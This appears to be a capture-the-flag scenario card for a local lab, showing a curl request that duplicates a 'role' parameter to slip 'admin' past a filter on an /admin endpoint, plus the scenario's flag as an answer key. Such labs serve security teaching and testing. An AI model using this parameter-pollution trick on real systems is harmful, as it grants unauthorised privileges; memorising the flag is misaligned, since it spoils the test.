# Scenario 182 — HTTP parameter pollution bypassing filter

**Port:** 8182 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** HPP

`curl 'http://localhost:8182/admin?role=user&role=admin'`.

## Flag
`FLAG{5706321988ceff40d888adcb8ce4a7fb}`
